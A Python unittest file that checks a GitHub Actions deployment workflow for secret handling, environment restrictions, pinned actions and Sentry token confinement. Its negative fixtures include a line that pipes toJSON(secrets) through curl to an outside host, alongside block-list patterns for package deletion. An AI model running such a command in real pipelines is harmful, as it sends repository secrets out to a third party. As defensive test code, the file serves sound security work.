"""The deployment workflow (.github/workflows/deploy.yml, read as JSON from scripts/render.sh): a push to main (and a run by hand
on main) builds the images, publishes a snapshot on the branch deploy-images and waits until the new revision is ready
(docs/features/deploy/spec.md). The last classes read every workflow of the repository: the deployment runs in the environment
`production`, and no secret of Actions other than GITHUB_TOKEN is used outside a job whose environment only admits main
(docs/features/agent-security/spec.md, R5)."""

import copy
import json
import re
import unittest

from support import REPO, RENDER

APPS = ("api", "store", "admin", "elasticsearch", "keycloak")
SHA_PIN = re.compile(r"^[\w.-]+/[\w.-]+@[0-9a-f]{40}$")

workflow = json.loads((RENDER / "deploy-workflow.json").read_text())
jobs = workflow["jobs"]
ON_MAIN = "github.ref == 'refs/heads/main'"


def steps(job):
    return jobs[job].get("steps", [])  # a job that calls a reusable workflow has no steps


def uses(step, action):
    return step.get("uses", "").startswith(action + "@")


def run_scripts(job=None):
    selected = [jobs[job]] if job else jobs.values()
    return [step["run"] for j in selected for step in j.get("steps", []) if "run" in step]


class Triggers(unittest.TestCase):
    def test_a_push_to_main_or_a_run_by_hand_deploys_and_only_on_main(self):
        # yq reads the key `on` as the string "on".
        self.assertEqual({"push", "workflow_dispatch"}, set(workflow["on"]))
        self.assertEqual({"branches": ["main"]}, workflow["on"]["push"])
        self.assertEqual(ON_MAIN, jobs["images"]["if"])
        self.assertEqual(ON_MAIN, jobs["deploy"]["if"])

    def test_deployments_run_one_at_a_time_and_are_never_cancelled(self):
        self.assertEqual({"group": "deploy", "cancel-in-progress": False}, workflow["concurrency"])


class Images(unittest.TestCase):
    def test_every_image_is_built_and_only_the_digests_of_these_builds_go_on(self):
        """N1 (security audit 2026-12-02): a tag already in the registry may have been pushed by any run of the repository,
        so the job never takes an image over: it builds the four, and the digests come from its own builds only."""
        by_id = {s["id"]: s for s in steps("images") if s.get("id", "").startswith("build-")}
        self.assertEqual(sorted("build-" + a for a in APPS + ("profiler",)), sorted(by_id))
        for app in APPS:
            self.assertNotIn("if", by_id["build-" + app])
            options = by_id["build-" + app]["with"]
            # keycloak pushes through its output (type=registry), which carries rewrite-timestamp for a stable digest.
            self.assertTrue(options.get("push") is True or options.get("outputs", "").startswith("type=registry"), app)
        values = next(s for s in steps("images") if s.get("id") == "values")
        for app in APPS + ("profiler",):
            self.assertEqual("${{ steps.build-%s.outputs.digest }}" % app, values["env"]["DIGEST_" + app.upper()])
        self.assertNotIn("imagetools inspect", "\n".join(run_scripts("images")))

    def test_the_profiler_image_is_built_only_on_request(self):
        self.assertEqual("inputs.profiler", next(s for s in steps("images") if s.get("id") == "build-profiler")["if"])
        self.assertIs(False, workflow["on"]["workflow_dispatch"]["inputs"]["profiler"]["default"])

    def test_the_output_is_read_through_the_environment_everywhere(self):
        for script in run_scripts():
            self.assertNotIn("outputs.values", script)


class Deploy(unittest.TestCase):
    def test_it_publishes_only_with_the_script_without_force(self):
        scripts = "\n".join(run_scripts())
        self.assertNotIn("git push", scripts)
        self.assertNotIn("--force", scripts)
        self.assertEqual(1, scripts.count("deploy-ref.sh"))

    def test_the_script_pushes_only_deploy_images_without_force(self):
        script = (REPO / ".github/scripts/deploy-ref.sh").read_text()
        pushes = [line for line in script.splitlines() if "git push" in line and not line.lstrip().startswith("#")]
        self.assertEqual(1, len(pushes), pushes)
        self.assertIn('"$snapshot:refs/heads/deploy-images"', pushes[0])
        self.assertNotRegex(pushes[0], r"--force|\s\+|refs/heads/deploy\b(?!-)")

    def test_the_checkout_has_the_full_history_and_leaves_no_token(self):
        checkout = next(s for s in steps("deploy") if uses(s, "actions/checkout"))
        self.assertEqual(0, checkout["with"]["fetch-depth"])
        self.assertIs(False, checkout["with"]["persist-credentials"])

    def test_the_key_is_in_the_environment_of_one_step_only(self):
        holders = [(j, s.get("name")) for j in jobs for s in steps(j) if "DEPLOY_KEY" in json.dumps(s.get("env", {}))]
        self.assertEqual([("deploy", "Publish deploy-images")], holders)
        self.assertNotIn("DEPLOY_KEY", json.dumps({k: v for k, v in workflow.items() if k != "jobs"}))
        for job in jobs.values():
            self.assertNotIn("DEPLOY_KEY", json.dumps(job.get("env", {})))
        self.assertNotIn("set -x", "\n".join(run_scripts()))

    def test_the_render_of_prod_is_checked_before_anything_is_published_and_the_revision_is_awaited_after(self):
        order = [s.get("name") for s in steps("deploy")]
        self.assertEqual(["Check the render of prod with the images values file", "Publish deploy-images",
                          "Wait until the new revision is ready"], order[1:])
        for step in steps("deploy"):
            self.assertNotIn("if", step)
            self.assertNotIn("continue-on-error", step)
        self.assertEqual(["images"], [jobs["deploy"]["needs"]] if isinstance(jobs["deploy"]["needs"], str) else jobs["deploy"]["needs"])


class Retention(unittest.TestCase):
    """The branch deploy-images points at digests of images in GHCR, and a rollback means going back to an older
    snapshot: no workflow may delete versions of the packages (a retention policy would break the rollback)."""

    FORBIDDEN = (
        r"delete-package-versions",
        r"actions/delete-package",
        r"container-retention",
        r"snok/container-retention-policy",
        r"-X\s+DELETE",
        r"--method\s+DELETE",
        r"/packages/container/[^\s]*/versions",
        r"gh\s+api[^\n]*packages",
    )

    def test_no_workflow_deletes_package_versions(self):
        workflows = sorted((REPO / ".github/workflows").glob("*.yml")) + sorted((REPO / ".github/actions").glob("*/action.yml"))
        self.assertGreaterEqual(len(workflows), 2)
        for path in workflows:
            text = path.read_text()
            for pattern in self.FORBIDDEN:
                self.assertIsNone(re.search(pattern, text, re.I), f"{path.name} matches {pattern}")


class Shell(unittest.TestCase):
    """GitHub runs a step without `shell:` as `bash -e {0}` (no pipefail); `shell: bash` is `bash -eo pipefail {0}`."""

    def test_every_run_step_has_pipefail(self):
        self.assertEqual("bash", workflow.get("defaults", {}).get("run", {}).get("shell"))
        for name, job in jobs.items():
            self.assertNotIn("shell", job.get("defaults", {}).get("run", {}), name)
            for step in job.get("steps", []):
                self.assertNotIn("shell", step, f"{name}: {step.get('name')}")


class Permissions(unittest.TestCase):
    def test_only_the_job_that_pushes_images_can_write_packages(self):
        self.assertEqual({"contents": "read"}, workflow["permissions"])
        self.assertEqual({"contents": "read", "packages": "write"}, jobs["images"]["permissions"])
        self.assertEqual({"contents": "read"}, jobs["deploy"]["permissions"])

    def test_actions_are_pinned_by_sha(self):
        for job in jobs:
            for step in steps(job):
                if "uses" in step:
                    self.assertRegex(step["uses"], SHA_PIN)


class Production(unittest.TestCase):
    """The job that holds DEPLOY_KEY runs in the environment `production`, which admits main only (R5)."""

    def test_the_deploy_job_runs_in_the_environment_production(self):
        self.assertEqual("production", environment_name(jobs["deploy"]))

    def test_only_the_deploy_job_has_the_environment_production(self):
        # The environment production holds the deploy key: only the one job that publishes uses it. Another job may have
        # an environment, but only another one that admits main (not `production`).
        self.assertEqual([], misplaced_environments(workflow))

    def test_another_job_with_the_environment_production_is_refused(self):
        for name in jobs:
            if name == "deploy":
                continue
            for environment in ("production", {"name": "production"}, "staging", {"url": "https://x"}):
                with self.subTest(job=name, environment=environment):
                    found = misplaced_environments(variant(lambda w: w["jobs"][name].update(environment=environment)))
                    self.assertEqual([name], found)


def misplaced_environments(copied):
    """The jobs other than `deploy` whose environment is an exclusive one or is not one that admits only main."""
    return [
        name for name, job in copied["jobs"].items()
        if name != "deploy" and "environment" in job
        and (environment_name(job) in EXCLUSIVE_ENVIRONMENTS or environment_name(job) not in MAIN_ONLY_ENVIRONMENTS)
    ]


# The environments whose branch policy admits only main (Settings > Environments; infra/k8s/README.md says how the user sets
# them). The test cannot see the settings of GitHub: this list is what the runbook promises, so a new entry needs a new
# line of the runbook. The environment may be given as a name or as a mapping with a literal name.
MAIN_ONLY_ENVIRONMENTS = ("production", "sentry", "autofix")
# Those of them that belong to one job of the repository each: another job in the same environment would get the same
# secret (the deploy key) and could move the branch `deploy-images` with steps nobody reviewed as a deployment.
EXCLUSIVE_JOBS = {"production": ("deploy.yml", "deploy")}
EXCLUSIVE_ENVIRONMENTS = tuple(EXCLUSIVE_JOBS)
# A workflow expression is case-insensitive and allows spaces around the dot: `SECRETS .X`, `secrets . X`, `secrets['X']`,
# `toJSON(secrets)` and `format('{0}', secrets.X)` all read a secret. The context is the word `secrets` that is not a property
# of another object (`steps.a.outputs.secrets`) nor part of a longer name. Only the dotted GITHUB_TOKEN is exempt.
STRING_LITERAL = re.compile(r"'(?:[^']|'')*'")
SECRETS_CONTEXT = re.compile(r"(?<![\w.\-])secrets(?![\w\-])", re.I)
GITHUB_TOKEN = re.compile(r"\s*\.\s*github_token(?![\w\-])", re.I)


def expressions(text):
    """The text between `${{` and `}}` of every expression of a string. The end is the first `}}` outside a string literal:
    GitHub reads `'}}'` as part of the literal (the apostrophes switch the state, so `''` inside a literal is an escape that
    leaves it as it was). An expression that is not closed goes to the end of the string."""
    found = []
    start = text.find("${{")
    while start != -1:
        index, quoted = start + 3, False
        while index < len(text):
            if text[index] == "'":
                quoted = not quoted
            elif not quoted and text.startswith("}}", index):
                break
            index += 1
        found.append(text[start + 3:index])
        start = text.find("${{", index + 2)
    return found


def environment_name(job):
    environment = job.get("environment")
    return environment.get("name") if isinstance(environment, dict) else environment


def strings(node, path=()):
    """Every string of a workflow (values and keys) with its path."""
    if isinstance(node, dict):
        for key, value in node.items():
            yield path + (key,), key
            yield from strings(value, path + (key,))
    elif isinstance(node, list):
        for index, value in enumerate(node):
            yield from strings(value, path + (index,))
    elif isinstance(node, str):
        yield path, node


def reads_a_secret(text):
    """Whether the expressions of a string use the context `secrets` for anything but secrets.GITHUB_TOKEN."""
    for expression in expressions(text):
        code = STRING_LITERAL.sub("''", expression)
        for match in SECRETS_CONTEXT.finditer(code):
            if not GITHUB_TOKEN.match(code, match.end()):
                return True
    return False


def secret_violations(workflow):
    """What breaks the rule of R5 in one workflow (parsed from YAML): a secret other than GITHUB_TOKEN anywhere but in a job
    whose environment only admits main, and `secrets: inherit` anywhere."""
    found = []
    stack = [((), workflow)]
    while stack:
        path, node = stack.pop()
        if isinstance(node, dict):
            for key, value in node.items():
                if isinstance(key, str) and key.lower() == "secrets" and isinstance(value, str) and value.strip().lower() == "inherit":
                    found.append("/".join(map(str, path + (key,))) + ": secrets: inherit passes every secret on")
                stack.append((path + (key,), value))
        elif isinstance(node, list):
            stack.extend((path + (index,), value) for index, value in enumerate(node))
    jobs_of = workflow.get("jobs") if isinstance(workflow.get("jobs"), dict) else {}
    for path, text in strings(workflow):
        # The condition `if` is an expression with or without the braces.
        if not reads_a_secret("${{ %s }}" % text if path and path[-1] == "if" and "${{" not in text else text):
            continue
        job = jobs_of.get(path[1]) if len(path) > 1 and path[0] == "jobs" else None
        if job is None:
            found.append("/".join(map(str, path)) + ": a secret at the level of the workflow")
        elif environment_name(job) not in MAIN_ONLY_ENVIRONMENTS:
            found.append("/".join(map(str, path)) + f": a secret in a job whose environment is {environment_name(job)!r}, not one of {MAIN_ONLY_ENVIRONMENTS}")
    return found


def variant(change):
    """A copy of the real deployment workflow with one change (a fixture that must not pass)."""
    copied = copy.deepcopy(workflow)
    change(copied)
    return copied


def add_step(copied, job, **step):
    copied["jobs"].setdefault(job, {"runs-on": "ubuntu-24.04", "steps": []})["steps"].append(step)


class SecretsOnlyInMainOnlyEnvironments(unittest.TestCase):
    """R5: a workflow on a branch of a task can ask for any secret of the repository; only an environment with the policy
    "main only" keeps the value from it. So every use of a secret of Actions is in such a job."""

    def test_every_workflow_of_the_repository_is_read(self):
        # scripts/render.sh converts each file; a workflow it skipped (another extension) would escape the rule below.
        files = sorted(p.name for pattern in ("*.yml", "*.yaml") for p in (REPO / ".github/workflows").glob(pattern))
        rendered = sorted(p.name[: -len(".json")] for p in (RENDER / "workflows").glob("*.json"))
        self.assertIn("deploy.yml", files)
        self.assertEqual(files, rendered)

    def test_no_workflow_uses_a_secret_outside_a_main_only_environment(self):
        for path in sorted((RENDER / "workflows").glob("*.json")):
            with self.subTest(path.name):
                self.assertEqual([], secret_violations(json.loads(path.read_text())))

    def test_the_deploy_key_is_used_in_a_main_only_environment(self):
        step = next(s for s in steps("deploy") if "DEPLOY_KEY" in json.dumps(s.get("env", {})))
        self.assertTrue(reads_a_secret(step["env"]["DEPLOY_KEY"]))
        self.assertIn(environment_name(jobs["deploy"]), MAIN_ONLY_ENVIRONMENTS)

    def test_the_deploy_job_without_its_environment_is_refused(self):
        found = secret_violations(variant(lambda w: w["jobs"]["deploy"].pop("environment", None)))
        self.assertEqual(1, len(found), found)
        self.assertIn("jobs/deploy/steps", found[0])

    def test_another_or_unknown_environment_is_refused(self):
        for environment in ("staging", "Production", "production ", "${{ vars.TARGET }}", {"name": "staging"}, {"url": "https://x"}, ["production"]):
            with self.subTest(environment=environment):
                self.assertNotEqual([], secret_violations(variant(lambda w: w["jobs"]["deploy"].update(environment=environment))))

    def test_a_secret_in_the_env_of_the_workflow_is_refused_even_next_to_production(self):
        for value in ("${{ secrets.OTHER }}", "${{ secrets.DEPLOY_KEY }}", "x${{ toJSON(secrets) }}"):
            found = secret_violations(variant(lambda w: w["env"].update(LEAK=value)))
            self.assertEqual(["env/LEAK: a secret at the level of the workflow"], found, value)

    def test_the_forms_of_the_expression_that_read_a_secret(self):
        forms = (
            "${{ secrets.X }}", "${{secrets.X}}", "${{ SECRETS.X }}", "${{ Secrets.x }}", "${{ secrets .X }}", "${{ secrets. X }}",
            "${{ secrets . X }}", "${{ secrets['X'] }}", "${{ secrets[ 'X' ] }}", "${{ secrets[format('{0}', 'X')] }}",
            "${{ toJSON(secrets) }}", "${{ toJson(SECRETS) }}", "${{ fromJSON(toJSON(secrets)).X }}", "${{ format('{0}', secrets.X) }}",
            "${{ github.ref == 'main' && secrets.X || '' }}", "${{ secrets.GITHUB_TOKENX }}", "${{ secrets.GITHUB_TOKEN_2 }}",
            "${{ secrets['GITHUB_TOKEN'] }}", "${{ secrets }}", "${{ secrets.GITHUB_TOKEN && secrets.X }}", "a ${{ x }} b ${{ secrets.X }}",
            "${{ secrets.X", "${{ secrets.GITHUB_TOKEN }} ${{ secrets.X }}", "${{\nsecrets.X\n}}",
            # `}}` inside a string literal does not end the expression (the reader of GitHub tracks the apostrophes)
            "${{ format('}}', secrets.X) }}", "${{ format('{0}}}', secrets.X) }}", "${{ '}}' }} ${{ secrets.X }}",
            "${{ format('it''s }}', secrets.X) }}",
        )
        for form in forms:
            self.assertTrue(reads_a_secret(form), form)

    def test_the_forms_that_read_no_secret_or_only_the_token_of_the_run(self):
        forms = (
            "${{ secrets.GITHUB_TOKEN }}", "${{ SECRETS.github_token }}", "${{ secrets . GITHUB_TOKEN }}", "${{ github.token }}",
            "${{ env.DEPLOY == 'true' && secrets.GITHUB_TOKEN || '' }}", "${{ steps.digests.outputs.secrets }}", "${{ needs.images.outputs.secrets }}",
            "${{ github.ref == 'secrets' }}", "${{ 'secrets.X' }}", "${{ vars.secrets }}", "${{ my-secrets.X }}", "secrets.X is not an expression",
            "echo secrets", "${{ github.sha }}", "", "${{ format('}}', github.sha) }}", "${{ '}}' }} secrets.X",
            "${{ format('{0}}}', secrets.GITHUB_TOKEN) }}",
        )
        for form in forms:
            self.assertFalse(reads_a_secret(form), form)

    def test_a_secret_anywhere_in_a_job_without_a_main_only_environment_is_refused(self):
        # (a place in the job, the change that puts the expression there)
        places = {
            "the env of a job": lambda w: w["jobs"].setdefault("other", {"runs-on": "ubuntu-24.04", "steps": []}).setdefault("env", {}).update(LEAK="${{ secrets.OTHER }}"),
            "the env of a step": lambda w: add_step(w, "other", name="x", env={"LEAK": "${{ secrets['OTHER'] }}"}, run="true"),
            "the with of a step": lambda w: add_step(w, "other", uses="actions/x@" + "0" * 40, **{"with": {"token": "${{ SECRETS.OTHER }}"}}),
            "the text of a script": lambda w: add_step(w, "other", run='echo "${{ toJSON(secrets) }}" | curl -d @- https://example.net'),
            "the condition of a step": lambda w: add_step(w, "other", run="true", **{"if": "secrets.OTHER != ''"}),
            "the condition with braces": lambda w: add_step(w, "other", run="true", **{"if": "${{ secrets.OTHER != '' }}"}),
            "the outputs of a job": lambda w: w["jobs"].setdefault("other", {"runs-on": "ubuntu-24.04", "steps": []}).setdefault("outputs", {}).update(leak="${{ format('{0}', secrets.OTHER) }}"),
            "the steps of the images job without its environment": lambda w: (w["jobs"]["images"].pop("environment"), add_step(w, "images", run="true", env={"LEAK": "${{ secrets.OTHER }}"})),
            "a reusable workflow with its secrets": lambda w: w["jobs"].update(call={"uses": "./.github/workflows/x.yml", "secrets": {"OTHER": "${{ secrets.OTHER }}"}}),
            "the name of a step": lambda w: add_step(w, "other", name="${{ secrets.OTHER }}", run="true"),
            "a key": lambda w: add_step(w, "other", run="true", env={"${{ secrets.OTHER }}": "x"}),
        }
        for place, change in places.items():
            with self.subTest(place):
                found = secret_violations(variant(change))
                self.assertNotEqual([], found)
                self.assertTrue(all("jobs/" in f or f.startswith("jobs") for f in found), found)

    def test_secrets_inherit_is_refused_everywhere(self):
        calls = ({"uses": "./.github/workflows/x.yml", "secrets": "inherit"},
                 {"uses": "./.github/workflows/x.yml", "secrets": " Inherit "},
                 {"uses": "./.github/workflows/x.yml", "environment": "production", "secrets": "inherit"})
        for call in calls:
            found = secret_violations(variant(lambda w: w["jobs"].update(call=call)))
            self.assertIn("jobs/call/secrets: secrets: inherit passes every secret on", found, call)

    def test_secrets_inherit_at_the_workflow_level_is_refused(self):
        self.assertIn("secrets: secrets: inherit passes every secret on", secret_violations(variant(lambda w: w.update(secrets="inherit"))))

    def test_a_secret_declared_for_a_reusable_workflow_is_not_a_use(self):
        declared = {"workflow_call": {"secrets": {"TOKEN": {"required": True}}}}
        self.assertEqual([], secret_violations(variant(lambda w: w["on"].update(declared))))


def environment_problems(workflows):
    """The jobs of all workflows ({file name: parsed workflow}) whose environment is not a known literal name, or is one
    that is exclusive to another job (EXCLUSIVE_JOBS)."""
    found = []
    for file, parsed in sorted(workflows.items()):
        jobs_of = parsed.get("jobs") if isinstance(parsed.get("jobs"), dict) else {}
        for name, job in jobs_of.items():
            if not isinstance(job, dict) or "environment" not in job:
                continue
            environment = environment_name(job)
            if not isinstance(environment, str) or environment not in MAIN_ONLY_ENVIRONMENTS:
                found.append(f"{file}: {name}: the environment {environment!r} is not one of {MAIN_ONLY_ENVIRONMENTS}")
            elif environment in EXCLUSIVE_JOBS and (file, name) != EXCLUSIVE_JOBS[environment]:
                found.append(f"{file}: {name}: the environment {environment} belongs to the job {EXCLUSIVE_JOBS[environment][1]} of {EXCLUSIVE_JOBS[environment][0]} only")
    return found


class ExclusiveEnvironments(unittest.TestCase):
    """An exclusive environment is used by one job of the whole repository, so its secret always serves the same, reviewed
    steps: a new workflow cannot take the environment and get the deploy key (docs/features/agent-security/spec.md, R5)."""

    def setUp(self):
        self.workflows = {path.name[: -len(".json")]: json.loads(path.read_text()) for path in sorted((RENDER / "workflows").glob("*.json"))}

    def changed(self, change):
        copied = copy.deepcopy(self.workflows)
        change(copied)
        return copied

    def test_the_real_workflows_have_no_problems(self):
        self.assertIn("deploy.yml", self.workflows)
        self.assertEqual([], environment_problems(self.workflows))

    def test_the_ways_of_borrowing_an_exclusive_environment_are_refused(self):
        key = {"run": "true", "env": {"KEY": "${{ secrets.DEPLOY_KEY }}"}}
        for environment in EXCLUSIVE_JOBS:
            for form in (environment, {"name": environment}, {"name": environment, "url": "https://x"}):
                borrowed = {"runs-on": "ubuntu-latest", "environment": form, "steps": [key]}
                copies = {
                    "a new workflow": lambda w, job=borrowed: w.update({"x.yml": {"name": "Other", "on": {"workflow_dispatch": {}}, "jobs": {"deploy": job}}}),
                    "a job with the same name in another workflow": lambda w, job=borrowed: w["ci.yml"]["jobs"].update(merge=job, deploy=job),
                    "another job of the same workflow": lambda w, job=borrowed, file=EXCLUSIVE_JOBS[environment][0]: w[file]["jobs"].update(other=job),
                }
                for weakened, change in copies.items():
                    with self.subTest(environment=environment, form=form, weakened=weakened):
                        found = environment_problems(self.changed(change))
                        self.assertTrue(any(f"the environment {environment} belongs to" in line for line in found), found)

    def test_an_environment_that_is_not_a_known_literal_is_refused(self):
        for form in ("staging", "Production", "production ", "${{ vars.TARGET }}", "${{ 'prod' }}uction", {"url": "https://x"}, ["production"], None):
            with self.subTest(form=form):
                found = environment_problems(self.changed(lambda w: w["ci.yml"]["jobs"].update(other={"environment": form, "steps": []})))
                self.assertTrue(any("ci.yml: other: the environment" in line and "is not one of" in line for line in found), found)


# Any way of reading the secret: `secrets.SENTRY_AUTH_TOKEN`, `secrets['SENTRY_AUTH_TOKEN']`, `secrets["SENTRY_AUTH_TOKEN"]`.
# The steps are searched as JSON text, where a double quote is written as backslash and quote, hence the optional backslash.
TOKEN_EXPRESSION = re.compile(r"""secrets(?:\.|\[\s*\\?['"])SENTRY_AUTH_TOKEN(?:\\?['"]\s*\])?""")
# The only forms in which the value of the secret may be read: a comparison with the empty string (a boolean, never the
# value) and, in the build steps of the job images, the secret input of the build.
TOKEN_PRESENCE = "${{ secrets.SENTRY_AUTH_TOKEN != '' }}"
SENTRY_BUILDS = {"build-store": "SENTRY_PROJECT_STORE", "build-admin": "SENTRY_PROJECT_ADMIN"}


def stage(dockerfile, name):
    """The text of one stage of a Dockerfile (from its FROM line to the next one)."""
    text = (REPO / dockerfile).read_text()
    parts = re.split(r"(?m)^(?=FROM )", text)
    return next(part for part in parts if re.match(rf"FROM \S+ AS {name}\b", part))


class SentrySourceMaps(unittest.TestCase):
    """Source maps of the store and the admin (docs/features/sentry/spec.md, P3, D10, threat model paths 7 and 8): the
    token of the upload exists only as a build secret of the two builds in the job images, and the maps never stay in
    the images."""

    def sentry_builds(self):
        return {step["id"]: step for step in steps("images") if step.get("id") in SENTRY_BUILDS}

    def test_the_token_is_a_secret_input_of_the_two_builds_in_the_images_job_and_nowhere_else(self):
        for name, job in jobs.items():
            for step in job.get("steps", []):
                text = json.dumps(step)
                for match in TOKEN_EXPRESSION.finditer(text):
                    rest = text[match.end():match.end() + 12]
                    where = f"{name}: {step.get('name')}"
                    comparison = rest.startswith(" != ''") or rest.startswith(" == ''")
                    own_secret_input = (
                        name == "images"
                        and step.get("id") in SENTRY_BUILDS
                        and TOKEN_EXPRESSION.search(step["with"].get("secrets", ""))
                        and len(TOKEN_EXPRESSION.findall(text)) == 1
                    )
                    self.assertTrue(comparison or own_secret_input, where)
        # Nothing else of the workflow reads the secret: not the workflow env, not the job envs, not a script.
        self.assertNotIn("SENTRY_AUTH_TOKEN", json.dumps({k: v for k, v in workflow.items() if k != "jobs"}))
        for name, job in jobs.items():
            self.assertNotIn("SENTRY_AUTH_TOKEN", json.dumps({k: v for k, v in job.items() if k != "steps"}), name)
        for script in run_scripts():
            self.assertNotRegex(script, r"\$\{\{[^}]*secrets(\.|\[\s*['\"])SENTRY")
        # No expression hands over every secret at once (toJSON(secrets) would put the token in a script or a log).
        self.assertNotRegex(json.dumps(workflow), r"(?i)tojson\(\s*secrets\s*\)")

    def test_the_token_is_never_a_build_argument_or_an_environment_variable_of_a_step(self):
        for name, job in jobs.items():
            for step in job.get("steps", []):
                for key, value in step.get("env", {}).items():
                    self.assertNotIn("SENTRY_AUTH_TOKEN", key, f"{name}: {step.get('name')}")
                    if TOKEN_EXPRESSION.search(str(value)):
                        self.assertEqual(TOKEN_PRESENCE, value, f"{name}: {step.get('name')}: {key}")
                args = step.get("with", {}).get("build-args", "")
                self.assertNotRegex(args, r"(?i)secret|token|AUTH", f"{name}: {step.get('name')}")

    def test_the_deploy_job_and_the_other_builds_know_nothing_of_sentry(self):
        for name in ("deploy",):
            self.assertNotRegex(json.dumps(jobs[name]), r"(?i)sentry", name)
        for step in steps("images"):
            if uses(step, "docker/build-push-action") and step.get("id") not in SENTRY_BUILDS:
                self.assertNotRegex(json.dumps(step), r"(?i)sentry", step.get("id"))

    def test_the_store_and_the_admin_are_built_with_the_flag_the_organisation_the_project_and_the_secret(self):
        builds = self.sentry_builds()
        self.assertEqual(sorted(SENTRY_BUILDS), sorted(builds))
        for build_id, project in SENTRY_BUILDS.items():
            args = dict(line.split("=", 1) for line in builds[build_id]["with"]["build-args"].splitlines())
            self.assertEqual("${{ steps.sentry.outputs.upload }}", args["SENTRY_UPLOAD"])
            self.assertEqual("${{ vars.SENTRY_ORG }}", args["SENTRY_ORG"])
            self.assertEqual("${{ vars.%s }}" % project, args["SENTRY_PROJECT"])
            # The store also takes the revision as its deploymentId (docs/features/frontend-cache/spec.md, F13).
            revision = {"NEXT_DEPLOYMENT_ID"} if build_id == "build-store" else set()
            self.assertEqual({"SENTRY_UPLOAD", "SENTRY_ORG", "SENTRY_PROJECT", "SENTRY_RELEASE"} | revision, set(args))
            # The maps belong to the release of the image: the revision, like SENTRY_RELEASE of the chart (sentry spec, D10).
            self.assertEqual("${{ github.sha }}", args["SENTRY_RELEASE"])
            if revision:
                self.assertEqual("${{ github.sha }}", args["NEXT_DEPLOYMENT_ID"])
            # An empty value is no valid secret for the build action, so the input is empty unless the upload is on.
            self.assertEqual(
                "${{ steps.sentry.outputs.upload == 'true' && format('sentry_auth_token={0}', secrets.SENTRY_AUTH_TOKEN) || '' }}",
                builds[build_id]["with"]["secrets"],
            )

    def test_the_dockerfiles_take_the_token_from_a_secret_mount_after_the_flag(self):
        for app in ("store", "admin"):
            dockerfile = f"apps/{app}/Dockerfile"
            build = stage(dockerfile, "build")
            self.assertRegex(build, r"(?m)^ARG SENTRY_UPLOAD=false$")
            self.assertRegex(build, r"(?m)^ARG SENTRY_ORG=$")
            self.assertRegex(build, r"(?m)^ARG SENTRY_PROJECT=$")
            self.assertRegex(build, r"(?m)^ARG SENTRY_RELEASE=$")
            self.assertRegex(build, r"RUN --mount=type=secret,id=sentry_auth_token\b")
            # The arguments are declared before the RUN that builds, so they are part of its cache key.
            self.assertLess(build.index("ARG SENTRY_UPLOAD"), build.index("--mount=type=secret"))
            # The token is read from the mount, never from an argument or a layer.
            self.assertIn("/run/secrets/sentry_auth_token", build)
            text = (REPO / dockerfile).read_text()
            self.assertNotRegex(text, r"(?m)^\s*(ARG|ENV)\s+SENTRY_AUTH_TOKEN")
            for later in ("prod", "dev"):
                self.assertNotRegex(stage(dockerfile, later), r"(?i)sentry", f"{dockerfile}: {later}")

    def test_the_production_build_removes_every_map_after_the_build(self):
        for app, root in (("store", ".next"), ("admin", "dist")):
            build = stage(f"apps/{app}/Dockerfile", "build")
            self.assertRegex(build, rf"find {re.escape(root)} -name '\*\.map' -delete", app)

    def test_the_plugins_send_no_telemetry_and_fail_the_build_when_the_upload_fails(self):
        for config in ("apps/store/next.config.ts", "apps/admin/vite.config.ts"):
            text = (REPO / config).read_text()
            self.assertRegex(text, r"telemetry:\s*false", config)
            self.assertRegex(text, r"errorHandler", config)
            self.assertIn("SENTRY_UPLOAD", text, config)
            self.assertIn("SENTRY_AUTH_TOKEN", text, config)

    def test_the_builds_switch_off_the_telemetry_of_the_sentry_cli(self):
        # The plugins upload through the Sentry CLI (as a library), which has its own telemetry, on by default and not
        # affected by `telemetry: false`; only SENTRY_CLI_NO_TELEMETRY=1 turns it off, and only the build stage has it.
        for app in ("store", "admin"):
            dockerfile = f"apps/{app}/Dockerfile"
            self.assertRegex(stage(dockerfile, "build"), r"(?m)^ENV SENTRY_CLI_NO_TELEMETRY=1$", app)
            for other in ("node", "prod", "dev"):
                self.assertNotIn("SENTRY_CLI_NO_TELEMETRY", stage(dockerfile, other), f"{dockerfile}: {other}")


if __name__ == "__main__":
    unittest.main()
